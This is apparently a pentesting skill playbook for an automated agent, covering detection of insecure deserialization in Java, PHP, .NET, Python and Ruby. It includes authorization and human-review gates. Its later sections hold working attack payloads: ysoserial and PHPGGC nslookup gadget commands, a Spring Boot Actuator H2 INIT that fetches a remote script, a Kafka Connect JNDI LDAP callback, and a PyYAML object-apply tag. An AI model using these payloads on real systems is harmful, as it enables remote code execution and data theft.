---
skill_id: skill.family.deserialization
name: Insecure Deserialization
version: 1.1.0
category: vulnerability_testing
family_id: deserialization
phase_ids:
- P10
- P12
- P17
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: high
noise_level: medium
requires_authorization: true
required_tools:
- nuclei-deserialization
optional_tools:
- interactsh-client
- curl-headers
fallback_tools:
- interactsh-client
- curl-headers
evidence_required:
- request_response_pair
- validation_signal
- oob_callback
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.vuln.deserialization
aliases:
- deserialization
- unsafe deserialization
- unserialize
- pickle
- java serialization
- ysoserial
- viewstate
- php object injection
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica deserialization (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

Insecure Deserialization — Objeto serializado malicioso processado — prova via OOB ou erro de parser específico.

Família canônica `deserialization` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.deserialization`.

# When To Use

- Fase(s) primária(s): P17
- Fases relacionadas: P10, P12, P17
- Gatilhos/aliases: deserialization, unsafe deserialization, unserialize, pickle, java serialization, ysoserial, viewstate, php object injection

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `nuclei-deserialization`

# Execution Strategy

1. identificar formato: Java (AC ED 00 05), PHP (O:8:), .NET (AAEAAAD), Python pickle (gASV)
2. ViewState: MAC desabilitado permite tampering de claims

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| nuclei-deserialization | templates | stage 1 |

# Payload Candidates

- `ViewState sem MAC`
- `cookie base64 com objeto serializado (pickle/java) identificado`

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: callback OOB após envio de objeto
- strong: tampering de ViewState aceito
- weak: presença de blob serializado sem prova de processamento inseguro

Política de evidência: deserialization: blob presente ≠ vulnerável; exigir processamento provado

# Validation Logic

- **Sinal de confirmação**: Objeto serializado malicioso processado — prova via OOB ou erro de parser específico.
- **Método seguro**: Payload OOB (DNS) ou gadget inócuo — sem gadget de RCE real.
- **Ferramentas de confirmação**: `nuclei-deserialization`, `interactsh-client`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.deserialization": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "deserialization"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.deserialization) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.deserialization — Insecure Deserialization Risk Validation

> Fonte: `skills/vulnerability_testing/deserialization.md` (superseded_by skill.family.deserialization)

### Objective

Validate insecure deserialization risk by identifying serialized data formats in application inputs, fingerprinting the technology stack, and testing for gadget chain execution risk using safe OOB callbacks. Actual gadget chain execution (RCE) requires explicit human review authorization — safe validation uses OOB DNS/HTTP callbacks only.

### When To Use

Use when reports or memory mention:
- Java serialization (`rO0AB` base64 or `0xaced0005` bytes in requests)
- PHP `unserialize()` with user-controlled data
- .NET `BinaryFormatter`, `ObjectStateFormatter` (VIEWSTATE), or `NetDataContractSerializer`
- Python `pickle` deserialization
- Ruby `Marshal.load` with user input
- Cookie or session data in base64 format that decodes to serialized object
- JBoss, WebLogic, Jenkins, Apache Struts known deserialization CVEs
- Telerik UI `RadAsyncUpload` handler (known .NET deserialization vector)

### Preconditions

- Serialized data input is in scope.
- OOB callback is explicitly authorized for deserialization testing.
- Gadget chain payload execution requires human review before any attempt.

### Offensive Reasoning

- O que essa descoberta pode permitir? Remote Code Execution via deserialization gadget chain.
- Isso pode gerar pivo? Yes, Java/PHP deserialization RCE = OS command execution.
- Isso pode expor credenciais? Yes, after RCE; file access is blocked without human review.
- Isso pode aumentar superficie? Yes, reveals unsafe deserialization sinks.
- Isso pode virar attack path? Yes, confirmed deserialization + gadget chain = critical RCE.

Common HackerOne deserialization patterns (TOPRCE):
- **Java deserialization (JBoss/Struts)**: `rO0AB...` base64 payload in POST body or cookie → gadget chain executes command.
- **PHP unserialize()**: User-controlled session data or cookie → PHP object injection → magic method chain.
- **.NET VIEWSTATE**: `__VIEWSTATE` parameter without `ViewStateUserKey` + MAC key leak → .NET deserialization RCE.
- **Python pickle**: API endpoints accepting pickle data → `__reduce__` executes arbitrary code.
- **Telerik RadAsyncUpload**: Encrypted deserialization in file upload handler → known exploit path.
- **Node.js serialize-javascript**: `unserialize(user_input)` with IIFE gadget.

### Execution Strategy

**HOW to identify serialized data formats:**
```bash
### Step 1: Identify base64 payloads in cookies, POST bodies, headers
### Java serialized: starts with "rO0AB" (base64 of 0xaced0005)
echo -n "rO0ABXNy..." | base64 -d | xxd | head
### Should show: ac ed 00 05 (Java serialization magic bytes)

### PHP serialized: starts with 'O:' (object), 'a:' (array), 's:' (string)
### Example: O:4:"User":2:{s:4:"name";s:5:"admin";s:4:"role";s:4:"user";}

### .NET serialized binary: starts with 00 01 00 00 00 or AAEAAAD...
### Python pickle: starts with 0x80 0x04 or '\x80\x04'
### Ruby Marshal: starts with \x04\x08

### Capture cookies and POST bodies for analysis
curl -sI "https://target.com/" | grep -i "set-cookie"
curl -s -X POST "https://target.com/login" \
  -d "user=test&pass=test" \
  -v 2>&1 | grep -iE "cookie:|content-type:|body"
```

**HOW to fingerprint Java deserialization:**
```bash
### Check if Java serialized data is accepted
### Baseline: send a valid Java-serialized benign object
### The magic bytes for Java serialization: AC ED 00 05

### Test 1: Check if endpoint accepts Java content-type
curl -s -X POST "https://target.com/api/endpoint" \
  -H "Content-Type: application/x-java-serialized-object" \
  -d $'\xac\xed\x00\x05' \
  -w "STATUS: %{http_code}\n"
### Different response from non-binary input = Java deserialization candidate

### Test 2: Check for ysoserial-generated OOB payload (authorized only)
### ysoserial CommonsCollections1 "nslookup OOB_HOST" | base64 | curl -X POST -d @- https://target.com/
### Only with authorization — OOB DNS hit confirms RCE gadget chain works
```

**HOW to test PHP object injection:**
```bash
### Step 1: Identify serialized cookie or parameter
curl -sI "https://target.com/" | grep -i "cookie"
### Example cookie: user=O:4:"User":1:{s:4:"name";s:5:"admin";}

### Step 2: Test for class injection (safe test — just change a string value)
### Inject modified serialized object with different string values
MODIFIED='O:4:"User":1:{s:4:"name";s:13:"injected_test";}'
ENCODED=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$MODIFIED'))")
curl -s "https://target.com/profile" \
  -H "Cookie: user=$ENCODED" \
  | grep -i "injected_test"
### If "injected_test" appears: PHP unserialize with user-controlled input confirmed

### Step 3: Check for magic methods in source/error messages
### Look for __wakeup, __destruct, __toString in error stack traces
```

**HOW to test .NET VIEWSTATE deserialization:**
```bash
### Step 1: Check if VIEWSTATE MAC validation is disabled
### Capture __VIEWSTATE from a form page
VIEWSTATE=$(curl -s "https://target.com/page.aspx" \
  | grep -oP '(?<=__VIEWSTATE" value=")[^"]+')
echo "VIEWSTATE length: ${#VIEWSTATE}"

### Step 2: Modify VIEWSTATE and check if MAC validation fails gracefully or ignores it
### Replace last few characters to break MAC
MODIFIED_VS="${VIEWSTATE:0:-10}AAAAAAAAAA"
curl -s -X POST "https://target.com/page.aspx" \
  -d "__VIEWSTATE=$MODIFIED_VS" \
  | grep -iE "error|exception|mac|validation"
### If no MAC error: VIEWSTATE MAC disabled → deserialization risk

### Step 3: Check for ViewStateDecryptionKey or machineKey in config
### Look for web.config in path traversal findings or information disclosure
```

**HOW to test using OOB callback (authorized only):**
```bash
### Only proceed with OOB deserialization testing when explicitly authorized
OOB_HOST="YOUR_HOST.interact.sh"

### Java: use ysoserial to generate OOB DNS lookup payload
### ysoserial CommonsCollections6 "nslookup $OOB_HOST" > deser_payload.bin
### curl -s -X POST https://target.com/api -d @deser_payload.bin

### PHP: PHPGGC to generate OOB DNS payload
### phpggc -o php_payload.bin -b Monolog/RCE1 system "nslookup $OOB_HOST"
### curl -s https://target.com/ -H "Cookie: data=$(cat php_payload.bin)"

### Monitor interactsh for DNS hit — confirms gadget chain executed
```

### Tool Mapping

- curl: serialized data probe and response analysis.
- nuclei: optional deserialization detection templates (ysoserial-based).
- interactsh: OOB callback for blind deserialization confirmation (authorized only).
- manual_http_probe: fallback for complex auth flows and binary payloads.

### Payload Candidates

Safe detection indicators (no gadget chain execution):
```
Java magic bytes: \xac\xed\x00\x05
Java base64 prefix: rO0AB
PHP serialized prefix: O:, a:, s:, i:
.NET base64: AAEAAAD
Python pickle: \x80\x04
```

Safe PHP modification (no code execution):
```
O:4:"User":1:{s:4:"name";s:13:"safe_test_val";}
```

OOB DNS callback (authorized only):
```
### ysoserial: DNS lookup via CommonsCollections or equivalent gadget
### PHPGGC: OOB DNS via available PHP gadget chains
```

### MCP Execution Requirements

Compile a Tool Plan for `curl` via MCP. Evidence must include: serialized format identified, technology stack, safe class/format modification result, and OOB callback log (if authorized). Gadget chain execution is blocked unless human review approves.

### Expected Evidence

For each deserialization test:

- `serialized_format`: Java / PHP / .NET / Python / Ruby — identified from magic bytes or format prefix.
- `input_location`: cookie name / POST parameter / HTTP header where serialized data appears.
- `technology_fingerprint`: Java version, PHP framework, .NET version (from error messages, headers).
- `safe_modification_result`: response when serialized data is safely modified (changed string value, not gadget).
- `oob_callback_received`: interactsh DNS/HTTP hit confirming gadget chain execution (authorized only).
- `gadget_chain_blocked`: explicit statement that RCE payloads were not sent without human review.
- `viewstate_mac_check`: for .NET — whether VIEWSTATE MAC validation is active.

**HOW to confirm deserialization vulnerability:**
- PHP: modified serialized object reflects different user data → `unserialize()` called with user input.
- Java: OOB DNS hit received after sending ysoserial payload → gadget chain executed (authorized only).
- .NET: VIEWSTATE with broken MAC accepted without error → MAC validation disabled.
- Error messages: stack trace mentions `ObjectInputStream`, `unserialize()`, `BinaryFormatter` → confirms the code path.

### Validation Logic

**HOW to validate — step by step:**

1. **Identify serialized format**: Decode base64 cookies/params and check magic bytes.
2. **Test safe modification**: Change a string value in the serialized object and confirm server uses it.
3. **For PHP**: If modified object's string values appear in response → `unserialize()` confirmed.
4. **For Java/OOB (authorized)**: Send ysoserial DNS lookup payload; wait for interactsh DNS hit.
5. **For .NET**: Test VIEWSTATE MAC; broken MAC accepted = deserialization risk.

Status decisions:
- `validated`: OOB callback received from server after gadget payload sent (authorized) OR safe PHP modification proves `unserialize()` is called with user input AND a dangerous class is available in the object graph.
- `partial`: Serialized format confirmed in user input but no gadget chain available in safe test OR OOB not authorized yet.
- `inconclusive`: Format detected but server rejects modifications; safe probes don't indicate processing.
- `blocked`: Gadget chain execution not authorized; OOB not permitted; requires human review.

### Retry Strategy

Try different serialization variants, encoding (URL-encoded binary, raw binary, base64), and content-type headers. For PHP, try different gadget classes if the target has multiple frameworks (Symfony, Laravel, Yii).

#### reddelexc Techniques (2.1.0)

##### SQLite JDBC Driver Exploitation via File Upload
When a Java app uses JDBC to connect to user-uploaded database files:
```bash
### 1. Create a SQLite file with malicious initialization SQL
sqlite3 malicious.db "CREATE TABLE x (a TEXT); INSERT INTO x VALUES ('test');"
### Upload malicious.db to any "import database" / "connect datasource" feature
### If app uses: jdbc:sqlite:/path/to/uploaded/malicious.db
### The JDBC driver may execute init SQL → script execution on connection
```

##### Java Deserialization via XMP JPEG Metadata
If an image processing service parses XMP metadata using a Java XML parser:
```bash
### Embed serialized Java object in XMP segment
### Tool: ysoserial + ExifTool XMP injection
### Create malicious JPEG with Java serialized payload in XMP:SubjectCode field
### Monitor interactsh for DNS callback when image is processed
exiftool -XMP:SubjectCode="$(python3 -c 'import base64; print(base64.b64encode(open("ysoserial.bin","rb").read()).decode())')" safe.jpg
```

##### Spring Boot Actuator → Deserialization → RCE
Spring Boot Actuator (`:8080/actuator/env`, `:8080/actuator/health`) often exposed without auth:
```bash
### Check if /env endpoint allows property modification (POST)
curl -X POST 'https://target.com:8080/actuator/env'   -H 'Content-Type: application/json'   -d '{"name": "spring.datasource.url", "value": "jdbc:h2:mem:testdb;TRACE_LEVEL_SYSTEM_OUT=3;INIT=RUNSCRIPT FROM '"'"'http://CALLBACK.oast.fun/h2-init.sql'"'"'"}'
### H2 INIT script allows OS command execution via EXEC_PROCESS
curl -X POST 'https://target.com:8080/actuator/restart'
```

##### XXE → Local File Read → PHP Unserialization → RCE Chain
Complete chain from XXE to RCE:
```
1. XXE reads /tmp/sess_PHPSESSID (PHP session file from /tmp or /var/lib/php/sessions)
2. Session file contains serialized PHP object → identify gadget class
3. Craft session file with malicious serialized object using phpggc
4. Write session file via XXE + write-enabled endpoint (or SSRF to redis SETEX)
5. Trigger deserialization by visiting the session endpoint
```

#### codebygk Techniques (3.0.0)

##### Kafka Connect JNDI RCE via SASL JAAS JndiLoginModule ($5,000)
Kafka Connect REST API allows configuring connectors with arbitrary SASL settings:
```bash
### Check if Kafka Connect API is exposed (default: 8083)
curl -s "http://target.com:8083/connectors" | head
### If accessible, inject JNDI via SASL config
curl -s -X POST "http://target.com:8083/connectors" \
  -H "Content-Type: application/json" \
  -d '{
    "name": "test-connector",
    "config": {
      "connector.class": "org.apache.kafka.connect.file.FileStreamSourceConnector",
      "sasl.jaas.config": "com.sun.security.auth.module.JndiLoginModule required userProvider=\"ldap://YOUR_HOST.interact.sh/a\";",
      "tasks.max": "1",
      "file": "/etc/passwd",
      "topic": "test"
    }
  }'
### Monitor interactsh for LDAP/DNS callback — confirms JNDI execution
```

##### Kredis JSON / Rails Deserialization (CVE-2023-27531 — $4,660)
Rails + Kredis stores Ruby objects in Redis via JSON; if user data flows into Kredis:
```bash
### Identify Rails apps using Kredis (gem 'kredis' in Gemfile, kredis_* fields)
### Check Redis-backed fields in user profile, settings, or session data
### Kredis JSON type calls JSON.parse → ActiveSupport::JSON.decode → Marshal.load on typed data
### Safe probe: set a kredis field to a plain string and check if it's deserialized
curl -s -X PATCH "https://target.com/profile" \
  -H "Cookie: $SESSION" -H "Content-Type: application/json" \
  -d '{"user":{"preferences":{"__type__":"String","value":"probe_test"}}}'
### Different error from normal JSON = typed deserialization confirmed
```

##### YAML Unsafe Load in Ruby/Python ($0-$2,000 range)
Applications accepting YAML input (config import, API payloads):
```bash
### Ruby YAML.load (not YAML.safe_load) with Psych 3.x allows object instantiation
### Safe probe: supply YAML with a safe Ruby object class
### Python PyYAML yaml.load without Loader=yaml.SafeLoader
python3 -c "import yaml; print(yaml.dump({'test': 'value'}))"
### Send YAML with !!python/object/apply:os.getenv ['HOME'] tag
### Expected safe response = value of HOME env; confirms RCE-capable code path
### Only send OOB DNS probe when explicitly authorized
```

### Chaining Opportunities

- Deserialization to RCE (human review required for gadget chain).
- VIEWSTATE deserialization → .NET code execution.
- PHP object injection → file include, SSRF, or ATO via magic methods.
- Java deserialization → OS command execution → credential access.

### False Positive Controls

- Confirm the application actually processes (not just stores) the serialized input.
- Confirm safe modification changes server behavior (not just reflected in echo).
- OOB callback must come from the target server's IP, not the tester's.
- Stack traces mentioning deserialization classes are indicators, not proof of exploitability.

### Post-Execution Updates

Update deserialization risk memory, gadget chain candidates, technology fingerprint and human review queue.

#### Changelog

##### 3.0.0
- Source: codebygk/hackerone-bug-bounty-reports
- Change type: technique_enrichment
- Added: Kafka Connect JNDI via SASL JAAS ($5k), Kredis JSON Rails deserialization CVE-2023-27531 ($4.6k), YAML unsafe load patterns.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.1.0
- Source: reddelexc/hackerone-reports
- Change type: technique_enrichment
- Added: SQLite JDBC exploitation via upload, Java deserialization via XMP JPEG, Spring Boot Actuator → H2 INIT → RCE, XXE→session→PHP unserialize→RCE chain from reddelexc.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 1.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: initial_skill
- Added learning: Java serialization (ysoserial/JBoss), PHP object injection, .NET VIEWSTATE MAC bypass, Python pickle, Telerik RadAsyncUpload patterns from TOPRCE.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
